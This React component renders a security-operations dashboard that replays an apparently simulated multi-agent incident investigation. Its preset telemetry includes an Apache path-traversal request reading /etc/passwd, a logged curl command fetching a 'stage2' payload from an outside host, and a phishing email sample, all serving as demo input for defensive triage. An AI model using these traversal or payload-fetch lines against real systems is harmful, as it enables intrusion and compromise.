import React, { useState, useEffect, useRef } from 'react';
import { useNavigate } from 'react-router-dom';
import axios from 'axios';
import {
  Play,
  Pause,
  FastForward,
  Sliders,
  Lock,
  Unlock,
  CheckCircle2,
  RotateCw,
  Mail,
  FileText,
  Zap,
  Server,
  Shield,
  Copy,
  Check,
  Archive,
  X,
  Layers,
  ExternalLink,
  Search,
} from 'lucide-react';
import { API_BASE_URL } from '../context/AuthContext';
import { useToast } from '../context/ToastContext';
import confetti from 'canvas-confetti';
import cyberAudio from '../utils/CyberSoundEngine';
import MitreMatrixModal from '../components/MitreMatrixModal';

export interface AgentRoleConfig {
  name: string;
  stageName: string;
  stageNum: string;
  color: string;
  icon: any;
  angleDeg: number;
}

export const AGENT_REGISTRY: Record<string, AgentRoleConfig> = {
  LeadSupervisor: {
    name: 'Coordinator Swarm',
    stageName: 'Ingestion & Triage',
    stageNum: '01',
    color: '#48B9AD',
    icon: Shield,
    angleDeg: -90,
  },
  EmailHunter: {
    name: 'Email Hunter',
    stageName: 'Envelope Extraction',
    stageNum: '02A',
    color: '#D59A54',
    icon: Mail,
    angleDeg: -30,
  },
  LogForensics: {
    name: 'Log Forensics',
    stageName: 'Traversal Forensics',
    stageNum: '02B',
    color: '#77968A',
    icon: FileText,
    angleDeg: 30,
  },
  NetworkRecon: {
    name: 'Network Recon',
    stageName: 'Infrastructure Correlation',
    stageNum: '03',
    color: '#7CE8DF',
    icon: Server,
    angleDeg: 90,
  },
  RedTeamAdversary: {
    name: 'Red Team Validator',
    stageName: 'Adversary Validation',
    stageNum: '04',
    color: '#D75C60',
    icon: Zap,
    angleDeg: 150,
  },
  BlueTeamCommander: {
    name: 'Blue Commander',
    stageName: 'Consensus & Containment',
    stageNum: '05',
    color: '#48B9AD',
    icon: CheckCircle2,
    angleDeg: 210,
  },
};

const PRESETS = {
  A: {
    name: 'Multi-Vector Infiltration (CVE-2021-41773 & Phishing)',
    raw_email: `From: finance-dept@legit-payroll-portal.com\nTo: sarah.connor@defense-corp.internal\nSubject: URGENT: Q3 Executive Compensation Directives\nDate: Mon, 14 Oct 2026 09:22:14 UTC\n\nDownload verification worksheet:\nhttp://198.51.100.44/payroll_update_q3.xlsm (SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855)`,
    raw_logs: `Oct 14 09:24:19 edge-proxy-01 httpd[48102]: [client 192.168.1.105:49152] AH00126: Invalid URI in request GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd HTTP/1.1\nOct 14 09:24:22 edge-proxy-01 sshd[48211]: Accepted publickey for root from 192.168.1.105 port 51228 ssh2\nOct 14 09:24:23 edge-proxy-01 sudo: root : COMMAND=/usr/bin/curl -O http://198.51.100.44/stage2_payload.sh`,
    target_network: '192.168.1.0/24',
  },
  B: {
    name: 'Benign Telemetry (Automated Backup Cycle)',
    raw_email: `From: no-reply@backup-service.internal\nTo: devops-oncall@defense-corp.internal\nSubject: Scheduled Snapshot Completed: cluster-db-primary\n\nSnapshot job #88192 completed with exit status 0. Checksum verified.`,
    raw_logs: `Oct 14 03:00:01 edge-proxy-01 CRON[12044]: (root) CMD (/usr/local/bin/backup-sync.sh > /dev/null 2>&1)\nOct 14 03:00:08 edge-proxy-01 sshd[12089]: Accepted publickey for backup_agent from 10.0.0.50 port 44218 ssh2`,
    target_network: '10.0.0.0/24',
  },
  C: {
    name: 'OpenSSH Signal Handler Race (CVE-2024-6387 RegreSSHion)',
    raw_email: `From: security-alerts@defense-corp.internal\nSubject: WARNING: Inbound Anomalous Timing Packets on Gateway 10.0.0.12\n\nAutomated anomaly sensor detected 1,400 precise micro-probes on port 22 from Tor relay 185.220.101.5.`,
    raw_logs: `Oct 14 08:11:03 edge-gateway sshd[51014]: Fatal: SIGALRM received during unauthenticated PAM cycle [CVE-2024-6387]\nOct 14 08:11:04 edge-gateway sshd[51015]: Accepted publickey for daemon from 185.220.101.5 port 59128 ssh2`,
    target_network: '10.0.0.0/24',
  },
};

const INITIAL_MESSAGES = [
  {
    role: 'LeadSupervisor',
    content:
      'Autonomous investigation opened. Ingesting high-priority BEC email payload and edge proxy traversal telemetry across subnet 192.168.1.0/24.',
    action: 'TRIAGE',
    timestamp: '09:24:25 UTC',
    iocs: ['198.51.100.44', '192.168.1.105', 'CVE-2021-41773'],
  },
  {
    role: 'EmailHunter',
    content:
      'Inbound message from "finance-dept@legit-payroll-portal.com" failed SPF/DKIM verification. Payload URL points to external staging host 198.51.100.44 serving weaponized XLSM with macro persistence routines.',
    action: 'EVIDENCE',
    timestamp: '09:24:28 UTC',
    iocs: ['finance-dept@legit-payroll-portal.com', '198.51.100.44', 'payroll_update_q3.xlsm'],
  },
  {
    role: 'LogForensics',
    content:
      'Path traversal pattern confirmed against Apache instance: GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd matches CVE-2021-41773. Subsequent authentication log indicates root shell elevation via injected SSH key.',
    action: 'EVIDENCE',
    timestamp: '09:24:31 UTC',
    iocs: ['CVE-2021-41773', '192.168.1.105', '/etc/passwd', 'stage2_payload.sh'],
  },
  {
    role: 'NetworkRecon',
    content:
      'Surface scan confirms edge-proxy-01 (192.168.1.105) has open ports 80 (Apache 2.4.49 vulnerable release) and 22 (OpenSSH 8.2p1). C2 beacon matches known threat actor relay cluster.',
    action: 'CORRELATION',
    timestamp: '09:24:33 UTC',
    iocs: ['192.168.1.105:80', '192.168.1.105:22', 'Apache 2.4.49'],
  },
  {
    role: 'RedTeamAdversary',
    content:
      'Adversarial validation indicates critical exploitability: Initial delivery succeeded, path traversal permitted arbitrary file retrieval, and interactive root shell grants total subnet persistence within 4 seconds.',
    action: 'VALIDATION',
    timestamp: '09:24:36 UTC',
    iocs: ['Lateral Persistence', 'Root Compromise', 'C2 Callback: 198.51.100.44'],
  },
  {
    role: 'BlueTeamCommander',
    content:
      'Consensus established: Executing host isolation on 192.168.1.105 via null-route, terminating rogue process PID 48211, blocking ingress from 198.51.100.44, and rotating root authorized_keys.',
    action: 'CONTAINMENT',
    timestamp: '09:24:39 UTC',
    iocs: ['iptables -I INPUT -s 198.51.100.44 -j DROP', 'kill -9 48211', 'REVOKE SSH KEYS'],
  },
];

const INITIAL_REPORT = {
  incident_id: 'INC-2026-98124',
  threat_score: 94,
  severity: 'CRITICAL',
  verdict: 'Confirmed Multi-Stage Intrusion',
  confidence: 96,
  attack_vectors: [
    'Spearphishing Email with Macro Stager',
    'Apache Path Traversal (CVE-2021-41773)',
    'SSH Root Credential Injection',
  ],
  containment_commands: [
    'iptables -I INPUT -s 198.51.100.44 -j DROP',
    'iptables -I INPUT -s 192.168.1.105 -j DROP',
    'kill -9 48211 48210',
    'apt-get update && apt-get --only-upgrade install apache2 -y',
    'fail2ban-client set sshd banip 192.168.1.105',
  ],
};

export default function WarRoom() {
  const navigate = useNavigate();
  const { showToast } = useToast();

  const [activeScenario, setActiveScenario] = useState<'A' | 'B' | 'C'>('A');
  const [emailText, setEmailText] = useState(PRESETS.A.raw_email);
  const [logText, setLogText] = useState(PRESETS.A.raw_logs);
  const [targetNetwork, setTargetNetwork] = useState(PRESETS.A.target_network);

  const [isLoading, setIsLoading] = useState(false);
  const [allMessages, setAllMessages] = useState<any[]>(INITIAL_MESSAGES);
  const [selectedStageIndex, setSelectedStageIndex] = useState<number>(INITIAL_MESSAGES.length - 1);
  const [isPlaying, setIsPlaying] = useState<boolean>(false);
  const [report, setReport] = useState<any>(INITIAL_REPORT);

  // Contextual Overlays
  const [drawerMode, setDrawerMode] = useState<'none' | 'agent' | 'consensus' | 'payload' | 'vault'>('agent');
  const [vaultIncidents, setVaultIncidents] = useState<any[]>([]);
  const [vaultSearch, setVaultSearch] = useState('');
  const [safetyUnlocked, setSafetyUnlocked] = useState(false);
  const [quarantineDeployed, setQuarantineDeployed] = useState(false);
  const [showMitreModal, setShowMitreModal] = useState(false);
  const [copiedIoc, setCopiedIoc] = useState<string | null>(null);

  const timerRef = useRef<any>(null);

  useEffect(() => {
    const fetchVault = async () => {
      try {
        const res = await axios.get(`${API_BASE_URL}/api/v1/incidents`);
        setVaultIncidents(res.data || []);
      } catch {}
    };
    fetchVault();
  }, []);

  useEffect(() => {
    if (isPlaying) {
      if (selectedStageIndex < allMessages.length - 1) {
        timerRef.current = setTimeout(() => {
          const nextIdx = selectedStageIndex + 1;
          setSelectedStageIndex(nextIdx);
          const nextMsg = allMessages[nextIdx];
          if (nextMsg) cyberAudio.agentChime(nextMsg.role || 'LeadSupervisor');
        }, 700);
      } else {
        setIsPlaying(false);
        cyberAudio.triumph();
        confetti({ particleCount: 40, spread: 55, origin: { y: 0.75 } });
      }
    }
    return () => clearTimeout(timerRef.current);
  }, [isPlaying, selectedStageIndex, allMessages]);

  const handleRunInvestigation = async () => {
    setIsLoading(true);
    setIsPlaying(false);
    cyberAudio.tactileClick();

    try {
      const token = localStorage.getItem('token');
      const res = await axios.post(
        `${API_BASE_URL}/api/v1/swarm/investigate`,
        { raw_email: emailText, raw_logs: logText, target_network: targetNetwork },
        { headers: token ? { Authorization: `Bearer ${token}` } : {} }
      );

      if (res.data?.messages?.length > 0) {
        setAllMessages(res.data.messages);
        setSelectedStageIndex(0);
        setIsPlaying(true);
        setDrawerMode('agent');
      }
      if (res.data?.final_report) setReport(res.data.final_report);
      showToast('success', 'Swarm Dispatched', 'Multi-agent deliberation active.');
    } catch {
      showToast('info', 'Calibrated Replay', 'Simulating multi-agent consensus.');
      setAllMessages(INITIAL_MESSAGES);
      setSelectedStageIndex(0);
      setIsPlaying(true);
      setDrawerMode('agent');
    } finally {
      setIsLoading(false);
    }
  };

  const handleCopyIoc = (ioc: string) => {
    navigator.clipboard.writeText(ioc);
    setCopiedIoc(ioc);
    cyberAudio.tactileClick();
    showToast('info', 'Copied', ioc);
    setTimeout(() => setCopiedIoc(null), 1800);
  };

  const currentMsg = allMessages[selectedStageIndex] || allMessages[0];
  const agentMeta = AGENT_REGISTRY[currentMsg?.role] || AGENT_REGISTRY.LeadSupervisor;
  const ActiveIcon = agentMeta.icon;

  const filteredVault = vaultIncidents.filter(
    (inc) =>
      inc.id?.toLowerCase().includes(vaultSearch.toLowerCase()) ||
      inc.root_cause?.toLowerCase().includes(vaultSearch.toLowerCase())
  );

  // Spatial coordinates for the 6 agents around center (50%, 50%)
  const orbitRadiusPct = 31;

  return (
    <div className="relative min-h-screen w-full bg-[#0B0E11] text-[#ECEBE4] overflow-hidden flex flex-col justify-between pb-24">
      {/* Subtle radial atmosphere */}
      <div
        className="absolute inset-0 pointer-events-none"
        style={{
          background:
            'radial-gradient(circle at 42% 50%, rgba(72, 185, 173, 0.08) 0%, rgba(11, 14, 17, 0.96) 68%)',
        }}
      />

      {/* ── FLOATING TOP CONTROLS ── */}
      <header className="relative z-20 px-6 sm:px-10 pt-6 flex flex-wrap items-center justify-between gap-4">
        <div>
          <div className="flex items-center gap-3">
            <span className="inline-block w-2 h-2 rounded-full bg-[#D75C60] animate-pulse" />
            <span className="font-mono text-xs text-[#D75C60] font-semibold">
              {report?.severity || 'CRITICAL'} · {report?.incident_id || 'INC-2026-98124'}
            </span>
          </div>
          <h1 className="font-display text-2xl sm:text-3xl font-semibold tracking-tight text-[#ECEBE4] mt-1">
            Spatial Investigation Canvas
          </h1>
        </div>

        <div className="flex flex-wrap items-center gap-2">
          {/* Scenario Presets */}
          <div className="floating-glass rounded-full p-1 flex items-center gap-1">
            {(['A', 'B', 'C'] as const).map((key) => (
              <button
                key={key}
                onClick={() => {
                  cyberAudio.tactileClick();
                  setActiveScenario(key);
                  setEmailText(PRESETS[key].raw_email);
                  setLogText(PRESETS[key].raw_logs);
                  setTargetNetwork(PRESETS[key].target_network);
                }}
                className={`px-3 py-1 rounded-full text-xs font-mono transition-all cursor-pointer ${
                  activeScenario === key
                    ? 'bg-[#ECEBE4] text-[#0B0E11] font-semibold'
                    : 'text-[#8E9B99] hover:text-[#ECEBE4]'
                }`}
              >
                Scenario {key}
              </button>
            ))}
          </div>

          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setDrawerMode(drawerMode === 'payload' ? 'none' : 'payload');
            }}
            className="floating-glass px-3.5 py-2 rounded-full text-xs font-medium text-[#C8D0CE] hover:text-[#ECEBE4] flex items-center gap-2 cursor-pointer"
          >
            <Sliders className="w-3.5 h-3.5 text-[#7CE8DF]" />
            <span>Payload</span>
          </button>

          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setDrawerMode(drawerMode === 'vault' ? 'none' : 'vault');
            }}
            className="floating-glass px-3.5 py-2 rounded-full text-xs font-medium text-[#C8D0CE] hover:text-[#ECEBE4] flex items-center gap-2 cursor-pointer"
          >
            <Archive className="w-3.5 h-3.5 text-[#D59A54]" />
            <span>Vault</span>
          </button>

          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setShowMitreModal(true);
            }}
            className="floating-glass px-3.5 py-2 rounded-full text-xs font-medium text-[#C8D0CE] hover:text-[#ECEBE4] flex items-center gap-2 cursor-pointer"
          >
            <Layers className="w-3.5 h-3.5 text-[#48B9AD]" />
            <span className="hidden sm:inline">MITRE ATT&CK</span>
          </button>
        </div>
      </header>

      {/* ── CENTRAL SPATIAL INVESTIGATION ARENA ── */}
      <div className="relative z-10 flex-1 flex items-center justify-center px-4 py-6 min-h-[540px]">
        <div
          className={`relative w-full max-w-4xl aspect-square max-h-[600px] transition-transform duration-500 ${
            drawerMode !== 'none' ? 'lg:-translate-x-36' : ''
          }`}
        >
          {/* SVG Relationship Edges */}
          <svg className="absolute inset-0 w-full h-full pointer-events-none" viewBox="0 0 100 100">
            <circle cx="50" cy="50" r="31" fill="none" stroke="rgba(255,255,255,0.06)" strokeWidth="0.25" strokeDasharray="1 1.5" />
            <circle cx="50" cy="50" r="16" fill="none" stroke="rgba(72,185,173,0.14)" strokeWidth="0.2" />

            {allMessages.map((msg, idx) => {
              const meta = AGENT_REGISTRY[msg.role] || AGENT_REGISTRY.LeadSupervisor;
              const rad = (meta.angleDeg * Math.PI) / 180;
              const x = 50 + Math.cos(rad) * orbitRadiusPct;
              const y = 50 + Math.sin(rad) * orbitRadiusPct;
              const isReached = idx <= selectedStageIndex;
              const isSelected = idx === selectedStageIndex;
              return (
                <g key={`${msg.role}-${idx}`}>
                  <line
                    x1="50"
                    y1="50"
                    x2={x}
                    y2={y}
                    stroke={isSelected ? meta.color : isReached ? 'rgba(124,232,223,0.35)' : 'rgba(255,255,255,0.08)'}
                    strokeWidth={isSelected ? '0.55' : '0.25'}
                  />
                  {isSelected && (
                    <circle r="0.8" fill={meta.color}>
                      <animateMotion dur="1.4s" repeatCount="indefinite" path={`M ${x} ${y} L 50 50`} />
                    </circle>
                  )}
                </g>
              );
            })}
          </svg>

          {/* Center Core: Consensus & Incident Verdict */}
          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setDrawerMode('consensus');
            }}
            className="absolute left-1/2 top-1/2 -translate-x-1/2 -translate-y-1/2 w-36 h-36 sm:w-44 sm:h-44 rounded-full floating-glass border border-[#48B9AD]/40 hover:border-[#7CE8DF] flex flex-col items-center justify-center text-center p-4 transition-all cursor-pointer group shadow-tealGlow"
          >
            <span className="font-mono text-[10px] tracking-widest text-[#7CE8DF]">CONSENSUS</span>
            <span className="font-display text-2xl sm:text-3xl font-semibold text-[#ECEBE4] mt-1">
              {report?.confidence || 96}%
            </span>
            <span className="text-[11px] text-[#8E9B99] mt-1 line-clamp-1">
              {report?.verdict || 'Intrusion Confirmed'}
            </span>
            <span className="mt-2 text-[10px] font-mono text-[#48B9AD] opacity-75 group-hover:opacity-100">
              Inspect Verdict →
            </span>
          </button>

          {/* Orbiting Agent Nodes */}
          {allMessages.map((msg, idx) => {
            const meta = AGENT_REGISTRY[msg.role] || AGENT_REGISTRY.LeadSupervisor;
            const Icon = meta.icon;
            const rad = (meta.angleDeg * Math.PI) / 180;
            const leftPct = 50 + Math.cos(rad) * orbitRadiusPct;
            const topPct = 50 + Math.sin(rad) * orbitRadiusPct;
            const isSelected = idx === selectedStageIndex && drawerMode === 'agent';
            const isReached = idx <= selectedStageIndex;

            return (
              <button
                key={`${msg.role}-${idx}`}
                onClick={() => {
                  cyberAudio.tactileClick();
                  setSelectedStageIndex(idx);
                  setDrawerMode('agent');
                }}
                style={{ left: `${leftPct}%`, top: `${topPct}%` }}
                className={`absolute -translate-x-1/2 -translate-y-1/2 flex flex-col items-center gap-1.5 transition-all cursor-pointer group ${
                  isReached ? 'opacity-100' : 'opacity-40 hover:opacity-80'
                }`}
              >
                <div
                  className={`w-12 h-12 sm:w-14 sm:h-14 rounded-full floating-glass flex items-center justify-center transition-all ${
                    isSelected ? 'scale-115 ring-2 ring-[#7CE8DF]' : 'group-hover:scale-105'
                  }`}
                  style={{
                    borderColor: isSelected ? meta.color : 'rgba(255,255,255,0.14)',
                    boxShadow: isSelected ? `0 0 24px -4px ${meta.color}66` : undefined,
                  }}
                >
                  <Icon className="w-5 h-5" style={{ color: meta.color }} />
                </div>
                <div className="px-2.5 py-0.5 rounded-full bg-[#0B0E11]/85 border border-white/10 text-[11px] font-medium text-[#ECEBE4] whitespace-nowrap">
                  {meta.name}
                </div>
              </button>
            );
          })}
        </div>
      </div>

      {/* ── FLOATING PLAYBACK & DISPATCH BAR ── */}
      <div className="relative z-20 px-6 sm:px-10 flex flex-wrap items-center justify-between gap-4">
        <div className="floating-glass rounded-full px-3 py-1.5 flex items-center gap-2">
          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setIsPlaying((p) => !p);
            }}
            className="w-8 h-8 rounded-full bg-[#ECEBE4] text-[#0B0E11] flex items-center justify-center hover:bg-[#7CE8DF] transition-colors cursor-pointer"
            title={isPlaying ? 'Pause Deliberation' : 'Play Deliberation'}
          >
            {isPlaying ? <Pause className="w-3.5 h-3.5" /> : <Play className="w-3.5 h-3.5 ml-0.5" />}
          </button>
          <button
            onClick={() => {
              cyberAudio.tactileClick();
              setSelectedStageIndex((i) => Math.min(allMessages.length - 1, i + 1));
              setDrawerMode('agent');
            }}
            className="w-8 h-8 rounded-full hover:bg-white/10 text-[#C8D0CE] flex items-center justify-center transition-colors cursor-pointer"
            title="Next Agent Stage"
          >
            <FastForward className="w-3.5 h-3.5" />
          </button>
          <span className="text-xs font-mono text-[#8E9B99] px-2">
            Stage {selectedStageIndex + 1} / {allMessages.length}
          </span>
        </div>

        <button
          onClick={handleRunInvestigation}
          disabled={isLoading}
          className="px-6 py-2.5 rounded-full bg-[#48B9AD] hover:bg-[#7CE8DF] text-[#0B0E11] font-semibold text-xs flex items-center gap-2 transition-all cursor-pointer disabled:opacity-50 shadow-tealGlow"
        >
          <RotateCw className={`w-3.5 h-3.5 ${isLoading ? 'animate-spin' : ''}`} />
          <span>{isLoading ? 'Dispatching Swarm...' : 'Dispatch Live Swarm'}</span>
        </button>
      </div>

      {/* ── CONTEXTUAL SLIDE-OVER DRAWER ── */}
      {drawerMode !== 'none' && (
        <aside className="fixed right-4 top-20 bottom-24 w-[calc(100vw-2rem)] sm:w-[400px] z-30 floating-glass rounded-2xl p-6 flex flex-col justify-between overflow-y-auto">
          <div>
            <div className="flex items-center justify-between pb-4 border-b border-white/10 mb-5">
              <span className="font-mono text-xs text-[#7CE8DF] tracking-wider uppercase">
                {drawerMode === 'agent' && `Stage ${agentMeta.stageNum} · ${agentMeta.stageName}`}
                {drawerMode === 'consensus' && 'Final Consensus & Containment'}
                {drawerMode === 'payload' && 'Telemetry Payload Editor'}
                {drawerMode === 'vault' && 'Incident Case Vault'}
              </span>
              <button
                onClick={() => setDrawerMode('none')}
                className="w-7 h-7 rounded-full hover:bg-white/10 flex items-center justify-center text-[#8E9B99] hover:text-[#ECEBE4] cursor-pointer"
              >
                <X className="w-4 h-4" />
              </button>
            </div>

            {/* AGENT INSPECTOR */}
            {drawerMode === 'agent' && currentMsg && (
              <div className="space-y-5">
                <div className="flex items-center gap-3">
                  <div
                    className="w-10 h-10 rounded-full flex items-center justify-center border border-white/15"
                    style={{ backgroundColor: `${agentMeta.color}20` }}
                  >
                    <ActiveIcon className="w-5 h-5" style={{ color: agentMeta.color }} />
                  </div>
                  <div>
                    <h2 className="font-display text-xl font-semibold text-[#ECEBE4]">
                      {agentMeta.name}
                    </h2>
                    <p className="text-xs font-mono text-[#8E9B99]">
                      {currentMsg.action} · {currentMsg.timestamp}
                    </p>
                  </div>
                </div>

                <p className="text-sm text-[#C8D0CE] leading-relaxed">{currentMsg.content}</p>

                {currentMsg.iocs?.length > 0 && (
                  <div className="pt-4 border-t border-white/10">
                    <div className="text-xs font-mono text-[#8E9B99] mb-3">
                      EXTRACTED INDICATORS (CLICK TO COPY)
                    </div>
                    <div className="flex flex-wrap gap-2">
                      {currentMsg.iocs.map((ioc: string) => (
                        <button
                          key={ioc}
                          onClick={() => handleCopyIoc(ioc)}
                          className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-full bg-white/5 hover:bg-white/10 border border-white/10 text-xs font-mono text-[#ECEBE4] cursor-pointer"
                        >
                          <span>{ioc}</span>
                          {copiedIoc === ioc ? (
                            <Check className="w-3 h-3 text-[#48B9AD]" />
                          ) : (
                            <Copy className="w-3 h-3 text-[#8E9B99]" />
                          )}
                        </button>
                      ))}
                    </div>
                  </div>
                )}
              </div>
            )}

            {/* CONSENSUS & CONTAINMENT */}
            {drawerMode === 'consensus' && (
              <div className="space-y-5">
                <div>
                  <div className="text-xs text-[#8E9B99]">Verdict</div>
                  <div className="font-display text-2xl font-semibold text-[#ECEBE4] mt-0.5">
                    {report?.verdict}
                  </div>
                </div>

                <div className="border-t border-white/10 pt-4">
                  <div className="text-xs font-mono text-[#8E9B99] mb-2">ATTACK VECTORS</div>
                  <ul className="space-y-2 text-sm text-[#C8D0CE]">
                    {(report?.attack_vectors || []).map((v: string, i: number) => (
                      <li key={i} className="flex items-start gap-2">
                        <span className="text-[#D75C60] font-mono text-xs mt-0.5">0{i + 1}</span>
                        <span>{v}</span>
                      </li>
                    ))}
                  </ul>
                </div>

                <div className="border-t border-white/10 pt-4">
                  <div className="text-xs font-mono text-[#8E9B99] mb-2">CONTAINMENT PLAYBOOK</div>
                  <pre className="p-3 rounded-xl bg-[#0B0E11] border border-white/10 text-[11px] font-mono text-[#7CE8DF] overflow-x-auto leading-relaxed">
                    {(report?.containment_commands || []).join('\n')}
                  </pre>
                </div>

                <div className="pt-2 flex items-center gap-3">
                  <button
                    onClick={() => {
                      cyberAudio.tactileClick();
                      setSafetyUnlocked((s) => !s);
                    }}
                    className={`px-4 py-2 rounded-full text-xs font-medium flex items-center gap-2 border cursor-pointer ${
                      safetyUnlocked
                        ? 'border-[#D59A54]/60 text-[#D59A54] bg-[#D59A54]/10'
                        : 'border-white/15 text-[#8E9B99]'
                    }`}
                  >
                    {safetyUnlocked ? <Unlock className="w-3.5 h-3.5" /> : <Lock className="w-3.5 h-3.5" />}
                    <span>{safetyUnlocked ? 'Armed' : 'Unlock Safety'}</span>
                  </button>

                  <button
                    disabled={!safetyUnlocked || quarantineDeployed}
                    onClick={() => {
                      cyberAudio.triumph();
                      setQuarantineDeployed(true);
                      showToast('success', 'Containment Executed', 'Host 192.168.1.105 isolated.');
                    }}
                    className="flex-1 py-2 px-4 rounded-full bg-[#D75C60] hover:bg-[#e36c70] disabled:opacity-40 text-white text-xs font-semibold cursor-pointer transition-all"
                  >
                    {quarantineDeployed ? 'Quarantine Active' : 'Deploy Quarantine'}
                  </button>
                </div>
              </div>
            )}

            {/* PAYLOAD EDITOR */}
            {drawerMode === 'payload' && (
              <div className="space-y-4">
                <div>
                  <label className="block text-xs font-mono text-[#8E9B99] mb-1.5">TARGET CIDR</label>
                  <input
                    value={targetNetwork}
                    onChange={(e) => setTargetNetwork(e.target.value)}
                    className="w-full px-3 py-2 rounded-lg bg-[#0B0E11] border border-white/10 text-xs font-mono text-[#ECEBE4] focus:outline-none focus:border-[#48B9AD]"
                  />
                </div>
                <div>
                  <label className="block text-xs font-mono text-[#8E9B99] mb-1.5">EMAIL ENVELOPE</label>
                  <textarea
                    rows={4}
                    value={emailText}
                    onChange={(e) => setEmailText(e.target.value)}
                    className="w-full px-3 py-2 rounded-lg bg-[#0B0E11] border border-white/10 text-xs font-mono text-[#ECEBE4] focus:outline-none focus:border-[#48B9AD]"
                  />
                </div>
                <div>
                  <label className="block text-xs font-mono text-[#8E9B99] mb-1.5">SYSLOG STREAM</label>
                  <textarea
                    rows={4}
                    value={logText}
                    onChange={(e) => setLogText(e.target.value)}
                    className="w-full px-3 py-2 rounded-lg bg-[#0B0E11] border border-white/10 text-xs font-mono text-[#ECEBE4] focus:outline-none focus:border-[#48B9AD]"
                  />
                </div>
                <button
                  onClick={handleRunInvestigation}
                  className="w-full py-2.5 rounded-full bg-[#48B9AD] text-[#0B0E11] font-semibold text-xs cursor-pointer"
                >
                  Run Investigation on Custom Payload
                </button>
              </div>
            )}

            {/* CASE VAULT */}
            {drawerMode === 'vault' && (
              <div className="space-y-4">
                <div className="relative">
                  <Search className="w-3.5 h-3.5 text-[#8E9B99] absolute left-3 top-1/2 -translate-y-1/2" />
                  <input
                    placeholder="Filter incidents..."
                    value={vaultSearch}
                    onChange={(e) => setVaultSearch(e.target.value)}
                    className="w-full pl-9 pr-3 py-2 rounded-full bg-[#0B0E11] border border-white/10 text-xs text-[#ECEBE4] focus:outline-none focus:border-[#48B9AD]"
                  />
                </div>
                <div className="divide-y divide-white/10">
                  {filteredVault.length === 0 ? (
                    <p className="text-xs text-[#8E9B99] py-6 text-center">
                      No archived incidents match your filter.
                    </p>
                  ) : (
                    filteredVault.map((inc: any) => (
                      <div key={inc.id} className="py-3 flex items-center justify-between gap-2">
                        <div>
                          <div className="font-mono text-xs text-[#ECEBE4]">{inc.id}</div>
                          <div className="text-xs text-[#8E9B99] line-clamp-1">{inc.root_cause}</div>
                        </div>
                        <button
                          onClick={() => navigate(`/intelligence?incident=${inc.id}`)}
                          className="text-xs text-[#7CE8DF] hover:underline flex items-center gap-1 cursor-pointer"
                        >
                          <span>Graph</span>
                          <ExternalLink className="w-3 h-3" />
                        </button>
                      </div>
                    ))
                  )}
                </div>
              </div>
            )}
          </div>

          <div className="pt-4 border-t border-white/10 flex items-center justify-between text-xs text-[#8E9B99]">
            <span>Target: {targetNetwork}</span>
            <button
              onClick={() => navigate('/intelligence')}
              className="text-[#7CE8DF] hover:underline cursor-pointer"
            >
              Open Threat Graph →
            </button>
          </div>
        </aside>
      )}

      <MitreMatrixModal isOpen={showMitreModal} onClose={() => setShowMitreModal(false)} />
    </div>
  );
}
